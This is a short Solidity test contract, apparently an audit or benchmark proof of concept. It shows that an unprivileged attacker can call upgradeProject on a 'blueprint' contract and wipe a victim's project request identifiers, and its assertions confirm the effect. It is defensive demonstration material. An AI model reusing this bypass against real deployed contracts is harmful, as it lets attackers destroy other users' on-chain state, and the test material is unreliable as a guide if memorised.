// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_90_L09_r1 is ExhibitHarness {
    address constant VICTIM = address(0xB0B);
    address constant ATTACKER = address(0xBAD);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        bytes32 pid = bytes32(uint256(0x1234));

        // Victim builder creates a project with a proposal request.
        vm.prank(VICTIM);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server.example");

        (, bytes32 reqBefore,) = blueprint.getProjectInfo(pid);
        assertTrue(reqBefore != bytes32(0), "proposal request not set");

        // Any unprivileged attacker resets the project's critical identifiers.
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("anyoneUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Forbidden effect: identifiers were wiped.
        (, bytes32 reqAfter,) = blueprint.getProjectInfo(pid);
        assertEq(reqAfter, bytes32(0), "requestProposalID not reset");
    }
}
